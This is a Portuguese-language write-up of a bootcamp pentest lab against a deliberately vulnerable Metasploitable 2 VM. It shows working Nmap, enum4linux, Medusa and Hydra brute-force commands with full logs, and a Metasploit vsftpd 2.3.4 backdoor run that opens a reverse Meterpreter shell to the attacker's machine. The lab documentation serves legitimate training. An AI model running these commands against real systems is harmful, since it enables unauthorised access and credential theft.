<div align="center">

# Desafio: Kali Linux, Medusa, Metasploitable 2 e DVWA

![Kali Linux](https://img.shields.io/badge/Kali%20Linux-557C94?style=for-the-badge&logo=kalilinux&logoColor=white)
![VirtualBox](https://img.shields.io/badge/VirtualBox-183A61?style=for-the-badge&logo=virtualbox&logoColor=white)
![Nmap](https://img.shields.io/badge/Nmap-black?style=for-the-badge&logo=nmap&logoColor=white)
![Metasploit](https://img.shields.io/badge/Metasploit-2596CD?style=for-the-badge&logo=metasploit&logoColor=white)
![Medusa](https://img.shields.io/badge/Medusa-A42E2B?style=for-the-badge)
![Hydra](https://img.shields.io/badge/Hydra-9A1750?style=for-the-badge)
![Crunch](https://img.shields.io/badge/Crunch-333333?style=for-the-badge)
![enum4linux](https://img.shields.io/badge/enum4linux-4B4B4B?style=for-the-badge)
![DVWA](https://img.shields.io/badge/DVWA-8B0000?style=for-the-badge)

</div>

## Sobre o desafio

Este repositório documenta um desafio de pentest realizado como parte de um bootcamp de cibersegurança. O objetivo foi simular um cenário de ataque controlado, partindo de uma máquina atacante (**Kali Linux**) contra uma máquina alvo intencionalmente vulnerável (**Metasploitable 2**), passando por descoberta de hosts, enumeração de serviços, ataques de força bruta em **FTP**, **SMB** (com enumeração prévia de usuários) e no formulário web do **DVWA**, além da exploração de uma vulnerabilidade real em um serviço FTP.

**Aviso:** todo o teste foi conduzido em um ambiente virtualizado, isolado e controlado, exclusivamente para fins educacionais. Nenhuma máquina ou sistema fora desse ambiente foi acessado ou afetado.

## Sumário

- [Preparação do Ambiente](#preparação-do-ambiente)
- [Descoberta de Hosts na Rede](#descoberta-de-hosts-na-rede)
  - [Identificação do Endereço IP](#identificação-do-endereço-ip)
  - [Varredura da Rede](#varredura-da-rede)
- [Enumeração de Serviços](#enumeração-de-serviços)
  - [Identificação de Portas e Serviços](#identificação-de-portas-e-serviços)
  - [Criação da Wordlist](#criação-da-wordlist)
  - [Ataque de Força Bruta com Medusa](#ataque-de-força-bruta-com-medusa)
  - [Exploração da Vulnerabilidade FTP com Metasploit](#exploração-da-vulnerabilidade-ftp-com-metasploit)
- [Enumeração e Ataque ao Serviço SMB](#enumeração-e-ataque-ao-serviço-smb)
  - [Identificação do Serviço SMB](#identificação-do-serviço-smb)
  - [Enumeração com enum4linux](#enumeração-com-enum4linux)
  - [Ataque de Força Bruta com Medusa (SMB)](#ataque-de-força-bruta-com-medusa-smb)
- [Ataque de Força Bruta no DVWA](#ataque-de-força-bruta-no-dvwa)
  - [Identificação do Formulário e dos Parâmetros](#identificação-do-formulário-e-dos-parâmetros)
  - [Tentativa com Medusa e Limitação Encontrada](#tentativa-com-medusa-e-limitação-encontrada)
  - [Ataque de Força Bruta com Hydra](#ataque-de-força-bruta-com-hydra)
- [Resultados](#resultados)
- [Conclusão](#conclusão)

---

## Preparação do Ambiente

Primeiro, foi necessário preparar um ambiente seguro para testes. Utilizei o **Oracle VirtualBox** como máquina virtual para instalar os dois sistemas necessários: o **Kali Linux**, que funcionou como a máquina do atacante, e o **Metasploitable 2**, que serviu como a máquina alvo, intencionalmente vulnerável.

Depois de configurar as duas máquinas corretamente na mesma rede, utilizando o modo **Placa de rede exclusiva de hospedeiro (Host-Only)**, procedi com o boot de ambos os sistemas para iniciar os testes.

<p align="center">
  <img src="./images/01.png" alt="Preparação do Ambiente" width="80%">
</p>

---

## Descoberta de Hosts na Rede

### Identificação do Endereço IP

Para iniciar os testes dentro da rede, primeiro identifiquei o IP da minha máquina atacante utilizando o comando `ifconfig`. Com isso, consegui descobrir também o intervalo de endereços IP da rede local. Como mostra o resultado abaixo, minha máquina está utilizando o endereço **192.168.56.102**, com máscara de sub-rede **255.255.255.0**, pertencendo à rede **192.168.56.0/24**.

```bash
$ ifconfig

eth0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>
    inet 192.168.56.102
    netmask 255.255.255.0
    broadcast 192.168.56.255
```

### Varredura da Rede

Com o IP da minha máquina e o intervalo de endereços da rede em mãos, fiz uma varredura utilizando o **Nmap** para identificar todos os dispositivos ativos e seus respectivos IPs.

O resultado mostra quatro dispositivos ativos. Como o endereço **192.168.56.102** já havia sido identificado como a própria máquina atacante, e os endereços **192.168.56.100** e **192.168.56.101** apresentam MACs associados ao Oracle VirtualBox, pude deduzir que o IP final **101** pertence à máquina alvo, o Metasploitable 2.

```bash
$ nmap -sn 192.168.56.0/24

Nmap scan report for 192.168.56.1
Host is up.

Nmap scan report for 192.168.56.100
Host is up.
MAC: 08:00:27:B4:1A:39

Nmap scan report for 192.168.56.101
Host is up.
MAC: 08:00:27:C4:07:87

Nmap scan report for 192.168.56.102
Host is up.

Nmap done: 256 IP addresses (4 hosts up)
```

---

## Enumeração de Serviços

### Identificação de Portas e Serviços

Após a identificação do alvo, pude partir para a enumeração, buscando possíveis vulnerabilidades exploráveis. Utilizei o comando `nmap -F 192.168.56.101` para realizar uma enumeração rápida. O comando retornou diversas oportunidades, mas neste desafio decidi focar no serviço **FTP**, identificado na porta **21**.

```bash
$ nmap -F 192.168.56.101

Starting Nmap 7.99
Nmap scan report for 192.168.56.101
Host is up (0.00017s latency).

Not shown: 82 closed tcp ports (reset)

PORT     STATE SERVICE
21/tcp   open  ftp
22/tcp   open  ssh
23/tcp   open  telnet
25/tcp   open  smtp
53/tcp   open  domain
80/tcp   open  http
111/tcp  open  rpcbind
139/tcp  open  netbios-ssn
445/tcp  open  microsoft-ds
513/tcp  open  login
514/tcp  open  shell
2049/tcp open  nfs
2121/tcp open  ccproxy-ftp
3306/tcp open  mysql
5432/tcp open  postgresql
5900/tcp open  vnc
6000/tcp open  X11
8009/tcp open  ajp13

MAC Address: 08:00:27:C4:07:87
(Oracle VirtualBox virtual NIC)
```

### Criação da Wordlist

Com a porta **FTP** aberta identificada, parti para a criação de uma wordlist básica e já direcionada ao resultado esperado, para não perder muito tempo. Para isso, utilizei a ferramenta **Crunch**, definindo 8 como o mínimo e o máximo de caracteres das palavras, além dos caracteres que poderiam ser usados nas combinações. O resultado foi armazenado em **list.txt**.

```bash
$ crunch 8 8 usermfnadoti > list.txt

Crunch will now generate the following amount of data:
3869835264 bytes
3690 MB
3 GB
0 TB
0 PB

Crunch will now generate the following number of lines:
429981696
```

### Ataque de Força Bruta com Medusa

Com a wordlist pronta, parti para o ataque de força bruta utilizando o Medusa. Montei o comando com a lista criada, mas o processo travou com um erro de segmentação. Imaginei que fosse por conta do tamanho da wordlist, quase 430 milhões de combinações geradas pelo Crunch, o que realmente costuma esgotar a memória disponível e derrubar o processo.

Parti então para uma lista básica, e, tentando novamente com a lista enxuta, obtive duas combinações corretas: `user:user` e `msfadmin:msfadmin`.

```bash
$ medusa -h 192.168.56.101 -U list.txt -P list.txt -M ftp -t 6
Medusa v2.3 [http://www.foofus.net] (C) JoMo-Kun / Foofus Networks <jmk@foofus.net>

zsh: segmentation fault  medusa -h 192.168.56.101 -U list.txt -P list.txt -M ftp -t 6

$ echo -e "user\nroot\nmsfadmin\nadmin\n123456\npassword" > list.txt
```

<details>
<summary>Ver log completo do ataque com Medusa</summary>

```text
$ medusa -h 192.168.56.101 -U list.txt -P list.txt -M ftp -t 6
Medusa v2.3 [http://www.foofus.net] (C) JoMo-Kun / Foofus Networks <jmk@foofus.net>

2026-12-01 21:14:31 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: user (1 of 6, 0 complete) Password: user (1 of 6 complete)
2026-12-01 21:14:31 ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: user Password: user [SUCCESS]
2026-12-01 21:14:35 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: user (1 of 6, 1 complete) Password: msfadmin (2 of 6 complete)
2026-12-01 21:14:35 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: user (1 of 6, 1 complete) Password: root (3 of 6 complete)
2026-12-01 21:14:35 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: user (1 of 6, 1 complete) Password: admin (4 of 6 complete)
2026-12-01 21:14:35 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: root (2 of 6, 1 complete) Password: user (1 of 6 complete)
2026-12-01 21:14:35 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 1 complete) User: user (1 of 6, 1 complete) Password: password (5 of 6 complete)
2026-12-01 21:14:35 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 1 complete) User: user (1 of 6, 1 complete) Password: 123456 (6 of 6 complete)
2026-12-01 21:14:38 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: root (2 of 6, 2 complete) Password: root (2 of 6 complete)
2026-12-01 21:14:38 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: root (2 of 6, 2 complete) Password: msfadmin (3 of 6 complete)
2026-12-01 21:14:38 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (3 of 6, 2 complete) Password: msfadmin (1 of 6 complete)
2026-12-01 21:14:38 ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
2026-12-01 21:14:38 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: root (2 of 6, 3 complete) Password: admin (4 of 6 complete)
2026-12-01 21:14:38 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: root (2 of 6, 3 complete) Password: 123456 (5 of 6 complete)
2026-12-01 21:14:38 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (3 of 6, 3 complete) Password: user (2 of 6 complete)
2026-12-01 21:14:38 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: root (2 of 6, 3 complete) Password: password (6 of 6 complete)
2026-12-01 21:14:41 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: admin (4 of 6, 3 complete) Password: user (1 of 6 complete)
2026-12-01 21:14:41 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (3 of 6, 3 complete) Password: root (3 of 6 complete)
2026-12-01 21:14:41 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 1 complete) User: admin (4 of 6, 4 complete) Password: root (2 of 6 complete)
2026-12-01 21:14:41 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 1 complete) User: admin (4 of 6, 4 complete) Password: msfadmin (3 of 6 complete)
2026-12-01 21:14:41 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 1 complete) User: admin (4 of 6, 4 complete) Password: admin (4 of 6 complete)
2026-12-01 21:14:41 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 1 complete) User: admin (4 of 6, 4 complete) Password: 123456 (5 of 6 complete)
2026-12-01 21:14:44 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 1 complete) User: 123456 (5 of 6, 4 complete) Password: user (1 of 6 complete)
2026-12-01 21:14:44 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 1 complete) User: admin (4 of 6, 4 complete) Password: password (6 of 6 complete)
2026-12-01 21:14:44 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 1 complete) User: 123456 (5 of 6, 5 complete) Password: root (2 of 6 complete)
2026-12-01 21:14:44 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 1 complete) User: 123456 (5 of 6, 5 complete) Password: msfadmin (3 of 6 complete)
2026-12-01 21:14:44 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 1 complete) User: 123456 (5 of 6, 5 complete) Password: admin (4 of 6 complete)
2026-12-01 21:14:44 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 1 complete) User: 123456 (5 of 6, 5 complete) Password: 123456 (5 of 6 complete)
2026-12-01 21:14:48 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 1 complete) User: 123456 (5 of 6, 5 complete) Password: password (6 of 6 complete)
2026-12-01 21:14:48 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 1 complete) User: password (6 of 6, 5 complete) Password: user (1 of 6 complete)
2026-12-01 21:14:48 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 1 complete) User: password (6 of 6, 6 complete) Password: root (2 of 6 complete)
2026-12-01 21:14:48 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 1 complete) User: password (6 of 6, 6 complete) Password: msfadmin (3 of 6 complete)
2026-12-01 21:14:48 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 1 complete) User: password (6 of 6, 6 complete) Password: admin (4 of 6 complete)
2026-12-01 21:14:48 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 1 complete) User: password (6 of 6, 6 complete) Password: 123456 (5 of 6 complete)
2026-12-01 21:14:51 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 1 complete) User: password (6 of 6, 6 complete) Password: password (6 of 6 complete)
```

</details>

### Exploração da Vulnerabilidade FTP com Metasploit

Outra maneira de explorar a vulnerabilidade da porta FTP aberta seria identificar a versão utilizada, a fim de encontrar um exploit já conhecido. Utilizei a flag `-sV` para verificar a versão do serviço, especificando a porta 21 como alvo.

Em seguida, utilizei o Metasploit, uma biblioteca com diversos exploits catalogados. Filtrei a busca pela versão encontrada e localizei um exploit compatível. Depois, indiquei o endereço do alvo e o da minha máquina para executar o comando. Com o comando `ls`, confirmei que estava dentro do diretório raiz do alvo.

```bash
$ nmap -sV -p 21 192.168.56.101

PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 2.3.4

$ msfconsole

msf > search vsftpd 2.3.4

exploit/unix/ftp/vsftpd_234_backdoor
VSFTPD 2.3.4 Backdoor Command Execution

msf > use exploit/unix/ftp/vsftpd_234_backdoor

[*] Using exploit/unix/ftp/vsftpd_234_backdoor

msf exploit(unix/ftp/vsftpd_234_backdoor) > set LHOST 192.168.56.102
LHOST => 192.168.56.102

msf exploit(unix/ftp/vsftpd_234_backdoor) > set RHOSTS 192.168.56.101
RHOSTS => 192.168.56.101

msf exploit(unix/ftp/vsftpd_234_backdoor) > run

[*] Started reverse TCP handler on 192.168.56.102:4444
[*] 192.168.56.101:21 - FTP banner hints its vulnerable: 220 (vsFTPd 2.3.4)
[+] 192.168.56.101:21 - The target appears to be vulnerable.
[+] 192.168.56.101:21 - Backdoor has been spawned!
[*] Meterpreter session 1 opened

meterpreter > ls

Listing: /

Name
----
bin
boot
cdrom
dev
etc
home
lib
root
tmp
usr
var

meterpreter >
```

---

## Enumeração e Ataque ao Serviço SMB

### Identificação do Serviço SMB

Assim como o serviço FTP estava exposto, também identifiquei o serviço **SMB** (Server Message Block), da Microsoft, com as portas **445** e **139** abertas. Para obter detalhes da máquina através do SMB, caso ele esteja mal configurado ou vulnerável, utilizei a ferramenta **enum4linux**, que permite extrair informações sensíveis como dados do sistema, usuários cadastrados e compartilhamentos.

```bash
$ nmap -sV -p 445,139 192.168.56.101

Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-02 19:54 -0500
Nmap scan report for 192.168.56.101
Host is up (0.00025s latency).

PORT    STATE SERVICE     VERSION
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
MAC Address: 08:00:27:C4:07:87 (Oracle VirtualBox virtual NIC)

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 11.30 seconds
```

### Enumeração com enum4linux

Com as portas confirmadas, rodei o `enum4linux` com a flag `-a` (enumeração completa) contra o alvo, salvando a saída em um arquivo para referência. O resultado mostrou que o servidor permite sessão nula, usando usuário e senha vazios.

```bash
$ enum4linux -a 192.168.56.101 | tee enumsmb.txt
```

A partir da sessão nula, o `enum4linux` extraiu:

- **Domínio/Workgroup:** `WORKGROUP`.
- **Sistema operacional:** Samba 3.0.20-Debian, identificado via `srvinfo`.
- **Compartilhamentos:** `print$`, `tmp`, `opt`, `IPC$` e `ADMIN$`.
- **Política de senha:** comprimento mínimo de 5 caracteres, sem exigência de complexidade e sem limite de bloqueio de conta.
- **Usuários locais enumerados:** 35 contas, incluindo `root`, `msfadmin` e `service`, cada uma com seu RID correspondente.

<details>
<summary>Ver saída completa do enum4linux</summary>

```text
Starting enum4linux v0.9.1 ( http://labs.portcullis.co.uk/application/enum4linux/ ) on 192.168.56.101

============================( Target Information )============================
Target ........... 192.168.56.101
RID Range ........ 500-550,1000-1050
Username ......... ''
Password ......... ''
Known Usernames .. administrator, guest, krbtgt, domain admins, root, bin, none

=============================( Enumerating Workgroup/Domain on 192.168.56.101 )=============================
[+] Got domain/workgroup name: WORKGROUP

=============================( Nbtstat Information for 192.168.56.101 )=============================
Looking up status of 192.168.56.101
        METASPLOITABLE  <00> -         B <ACTIVE>  Workstation Service
        METASPLOITABLE  <03> -         B <ACTIVE>  Messenger Service
        METASPLOITABLE  <20> -         B <ACTIVE>  File Server Service
        ..__MSBROWSE__. <01> - <GROUP> B <ACTIVE>  Master Browser
        WORKGROUP       <00> - <GROUP> B <ACTIVE>  Domain/Workgroup Name
        WORKGROUP       <1d> -         B <ACTIVE>  Master Browser
        WORKGROUP       <1e> - <GROUP> B <ACTIVE>  Browser Service Elections

        MAC Address = 00-00-00-00-00-00

=============================( Session Check on 192.168.56.101 )=============================
[+] Server 192.168.56.101 allows sessions using username '', password ''

=============================( Getting domain SID for 192.168.56.101 )=============================
Domain Name: WORKGROUP
Domain Sid: (NULL SID)
[+] Can't determine if host is part of domain or part of a workgroup

=============================( OS information on 192.168.56.101 )=============================
[+] Got OS info for 192.168.56.101 from srvinfo:
        METASPLOITABLE Wk Sv PrQ Unx NT SNT metasploitable server (Samba 3.0.20-Debian)
        platform_id     :       500
        os version      :       4.9
        server type     :       0x9a03

=============================( Users on 192.168.56.101 )=============================
user:[games] rid:[0x3f2]        user:[nobody] rid:[0x1f5]       user:[bind] rid:[0x4ba]
user:[proxy] rid:[0x402]        user:[syslog] rid:[0x4b4]       user:[user] rid:[0xbba]
user:[www-data] rid:[0x42a]     user:[root] rid:[0x3e8]         user:[news] rid:[0x3fa]
user:[postgres] rid:[0x4c0]     user:[bin] rid:[0x3ec]          user:[mail] rid:[0x3f8]
user:[distccd] rid:[0x4c6]      user:[proftpd] rid:[0x4ca]      user:[dhcp] rid:[0x4b2]
user:[daemon] rid:[0x3ea]       user:[sshd] rid:[0x4b8]         user:[man] rid:[0x3f4]
user:[lp] rid:[0x3f6]           user:[mysql] rid:[0x4c2]        user:[gnats] rid:[0x43a]
user:[libuuid] rid:[0x4b0]      user:[backup] rid:[0x42c]       user:[msfadmin] rid:[0xbb8]
user:[telnetd] rid:[0x4c8]      user:[sys] rid:[0x3ee]          user:[klog] rid:[0x4b6]
user:[postfix] rid:[0x4bc]      user:[service] rid:[0xbbc]      user:[list] rid:[0x434]
user:[irc] rid:[0x436]          user:[ftp] rid:[0x4be]          user:[tomcat55] rid:[0x4c4]
user:[sync] rid:[0x3f0]         user:[uucp] rid:[0x3fc]

=============================( Share Enumeration on 192.168.56.101 )=============================
        Sharename       Type      Comment
        ---------       ----      -------
        print$          Disk      Printer Drivers
        tmp             Disk      oh noes!
        opt             Disk
        IPC$            IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
        ADMIN$          IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))

[+] Attempting to map shares on 192.168.56.101
//192.168.56.101/print$        Mapping: DENIED   Listing: N/A    Writing: N/A
//192.168.56.101/tmp           Mapping: OK       Listing: OK     Writing: N/A
//192.168.56.101/opt           Mapping: DENIED   Listing: N/A    Writing: N/A
//192.168.56.101/IPC$          Mapping: N/A      Listing: N/A    Writing: N/A
//192.168.56.101/ADMIN$        Mapping: DENIED   Listing: N/A    Writing: N/A

=============================( Password Policy Information for 192.168.56.101 )=============================
[+] Attaching to 192.168.56.101 using a NULL share
[+] Trying protocol 139/SMB...
[+] Found domain(s):
        [+] METASPLOITABLE
        [+] Builtin

[+] Password Info for Domain: METASPLOITABLE
        [+] Minimum password length: 5
        [+] Password history length: None
        [+] Maximum password age: Not Set
        [+] Password Complexity Flags: 000000
                [+] Domain Refuse Password Change: 0
                [+] Domain Password Store Cleartext: 0
                [+] Domain Password No Clear Change: 0
                [+] Domain Password No Anon Change: 0
                [+] Domain Password Complex: 0
                [+] Domain Password Lockout Admins: 0

        [+] Minimum password age: None
        [+] Reset Account Lockout Counter: 30 minutes
        [+] Locked Account Duration: 30 minutes
        [+] Account Lockout Threshold: None
        [+] Forced Log off Time: Not Set

[+] Retrieved partial password policy with rpcclient:
        Password Complexity: Disabled
        Minimum Password Length: 0

=============================( Users on 192.168.56.101 via RID cycling (RIDS: 500-550,1000-1050) )=============================
[I] Found new SID: S-1-5-21-1042354039-2475377354-766472396
[+] Enumerating users using SID S-1-5-21-1042354039-2475377354-766472396 and logon username '', password ''

S-1-5-21-1042354039-2475377354-766472396-500  METASPLOITABLE\Administrator (Local User)
S-1-5-21-1042354039-2475377354-766472396-501  METASPLOITABLE\nobody (Local User)
S-1-5-21-1042354039-2475377354-766472396-512  METASPLOITABLE\Domain Admins (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-513  METASPLOITABLE\Domain Users (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-514  METASPLOITABLE\Domain Guests (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1000 METASPLOITABLE\root (Local User)
S-1-5-21-1042354039-2475377354-766472396-1002 METASPLOITABLE\daemon (Local User)
S-1-5-21-1042354039-2475377354-766472396-1004 METASPLOITABLE\bin (Local User)
S-1-5-21-1042354039-2475377354-766472396-1006 METASPLOITABLE\sys (Local User)
S-1-5-21-1042354039-2475377354-766472396-1008 METASPLOITABLE\sync (Local User)
S-1-5-21-1042354039-2475377354-766472396-1010 METASPLOITABLE\games (Local User)
S-1-5-21-1042354039-2475377354-766472396-1012 METASPLOITABLE\man (Local User)
S-1-5-21-1042354039-2475377354-766472396-1014 METASPLOITABLE\lp (Local User)
S-1-5-21-1042354039-2475377354-766472396-1016 METASPLOITABLE\mail (Local User)
S-1-5-21-1042354039-2475377354-766472396-1018 METASPLOITABLE\news (Local User)
S-1-5-21-1042354039-2475377354-766472396-1020 METASPLOITABLE\uucp (Local User)
S-1-5-21-1042354039-2475377354-766472396-1026 METASPLOITABLE\proxy (Local User)

[+] enum4linux complete.
```

</details>

### Ataque de Força Bruta com Medusa (SMB)

Com a lista de usuários em mãos, pude montar uma wordlist de usuários já direcionada: a parte do usuário deixou de ser um mistério, restando apenas descobrir a senha correta. Apliquei o ataque com o Medusa novamente, na mesma estrutura utilizada no FTP, mudando apenas o parâmetro de módulo (`-M`) para `smbnt`, equivalente ao serviço SMB. O resultado foi a combinação `msfadmin:msfadmin`.

```bash
$ echo -e "user\nmsfadmin\nservice" > smbu.txt
$ echo -e "password\n123456\nWelcome123\nmsfadmin" > smbp.txt

$ medusa -h 192.168.56.101 -U smbu.txt -P smbp.txt -M smbnt
Medusa v2.3 [http://www.foofus.net] (C) JoMo-Kun / Foofus Networks <jmk@foofus.net>

ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 User: user Password: password
ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 User: user Password: 123456
ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 User: user Password: Welcome123
ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 User: user Password: msfadmin
ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 User: msfadmin Password: password
ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 User: msfadmin Password: 123456
ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 User: msfadmin Password: Welcome123
ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin
ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 User: service Password: password
ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 User: service Password: 123456
ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 User: service Password: Welcome123
ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 User: service Password: msfadmin
```

---

## Ataque de Força Bruta no DVWA

### Identificação do Formulário e dos Parâmetros

Da mesma forma dos ataques anteriores de força bruta aos serviços abertos, é possível, com algumas diferenças, aplicá-los a formulários web. Como exemplo, utilizei o **DVWA**, formulário vulnerável que já vem incluído no sistema da máquina alvo, o Metasploitable 2.

O formulário pode ser acessado pelo navegador, no endereço `192.168.56.101/dvwa/login.php`. Ele é bem simples: tem apenas os dois campos e o botão para efetuar a comunicação com o servidor. Para realizar o ataque, porém, é necessário identificar os parâmetros exatos que serão enviados, além de uma forma de identificar se a tentativa obteve sucesso ou não.

Para os parâmetros, utilizei o modo desenvolvedor, acionado pela tecla F12. Dentre as abas disponíveis, a aba Network é a que interessa: nela é possível identificar quais valores passam pelo fluxo da comunicação com o servidor, para que o Medusa possa reproduzi-los corretamente.

Estando na aba Network, executei uma tentativa de login para observar a requisição feita pelo método POST, responsável por enviar os dados ao servidor, e assim identifiquei os parâmetros utilizados.

<p align="center">
  <img src="./images/02.png" alt="Identificação dos parâmetros no DVWA" width="80%">
</p>

### Tentativa com Medusa e Limitação Encontrada

Segui a mesma lógica dos ataques anteriores: informei o IP do alvo, a lista de usuários, a lista de senhas e o módulo correspondente ao serviço, nesse caso o `web-form`, usado para formulários web. Esse módulo espera três parâmetros: `FORM` (a página do formulário), `FORM-DATA` (o método e os campos enviados) e `DENY-SIGNAL` (o texto que indica falha na tentativa).

```bash
$ medusa -h 192.168.56.101 -U list.txt -P list.txt -M web-form -m FORM:"/dvwa/login.php" -m FORM-DATA:"post?username=&password=&Login=Login" -m DENY-SIGNAL:"Login failed"

Medusa v2.3 [http://www.foofus.net] (C) JoMo-Kun / Foofus Networks <jmk@foofus.net>

ERROR: The answer was NOT successfully received, understood, and accepted while trying user user: error code 302
```

O comando estava correto, mas o ataque não funcionou. O erro `error code 302` indica que o módulo `web-form` do Medusa não sabe lidar com respostas de redirecionamento HTTP, que é exatamente como o DVWA responde a uma tentativa de login: em vez de devolver a mensagem de erro diretamente em uma resposta 200, ele redireciona para `login.php` em caso de falha ou para `index.php` em caso de sucesso. Essa limitação é uma falha conhecida e antiga do módulo, registrada desde 2009 em um relatório de bug do próprio pacote Medusa, e segue sem correção.

### Ataque de Força Bruta com Hydra

Diante dessa limitação do Medusa, optei por utilizar o **Hydra** para esse cenário específico, já que seu módulo `http-post-form` trata corretamente esse tipo de redirecionamento. A lógica do ataque é a mesma, mudando apenas a sintaxe do comando, que passa os parâmetros de usuário, senha, campos do formulário e indicador de falha em uma única string.

```bash
$ hydra -L list.txt -P list.txt 192.168.56.101 http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed"

Hydra v9.7 (c) 2023 by van Hauser/THC & David Maciejak
Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-12-04 16:08:03

[DATA] max 16 tasks per 1 server, overall 16 tasks, 36 login tries (l:6/p:6), ~3 tries per task
[DATA] attacking http-post-form://192.168.56.101:80/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed
[80][http-post-form] host: 192.168.56.101   login: admin   password: password
1 of 1 target successfully completed, 1 valid password found

Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2026-12-04 16:08:05
```

O resultado confirmou a combinação `admin:password` como válida para o login do DVWA.

---

## Resultados

| Serviço | Ferramenta | Usuário | Senha | Observação |
|---|---|---|---|---|
| FTP | Medusa | `user` | `user` | Força bruta com wordlist enxuta |
| FTP | Medusa | `msfadmin` | `msfadmin` | Força bruta com wordlist enxuta |
| FTP | Metasploit | n/a | n/a | Acesso root via exploit do vsFTPd 2.3.4 |
| SMB | Medusa | `msfadmin` | `msfadmin` | Usuário obtido via enumeração com enum4linux |
| DVWA | Hydra | `admin` | `password` | Medusa não funcionou neste alvo (ver seção acima) |

---

## Conclusão

Com esses testes, pude compreender melhor como vulnerabilidades em serviços expostos podem comprometer a segurança de um sistema e como podem ser exploradas na prática. Mesmo falhas aparentemente simples, como o uso de versões vulneráveis de serviços FTP ou credenciais fracas, podem permitir que um invasor obtenha acesso não autorizado à máquina.

**Principais aprendizados:**

- Credenciais fracas ou padrão são uma das portas de entrada mais simples para um invasor.
- Serviços desnecessários expostos ampliam a superfície de ataque e devem ser desativados sempre que possível.
- Manter sistemas e softwares atualizados é essencial para corrigir vulnerabilidades conhecidas, como a do vsFTPd 2.3.4.
- Sessões nulas habilitadas em SMB permitem enumerar usuários, compartilhamentos e política de senha sem qualquer autenticação. Essa é uma das primeiras configurações a serem revisadas em um servidor Samba.
- Políticas de senha fracas (sem exigência de complexidade e sem limite de tentativas) tornam qualquer serviço, mesmo com usuários desconhecidos a princípio, vulnerável a ataques de força bruta assim que a enumeração revela os nomes de conta.
- Formulários web sem limite de tentativas de login (como no DVWA) ficam igualmente expostos a força bruta, e nem sempre a mesma ferramenta funciona em todos os cenários: entender as limitações de cada módulo e saber adaptar a abordagem faz parte do processo.
- Um processo estruturado de reconhecimento, enumeração e exploração torna o pentest replicável e documentável.

<div align="center">

---

Desafio desenvolvido como parte de um bootcamp de cibersegurança.

</div>
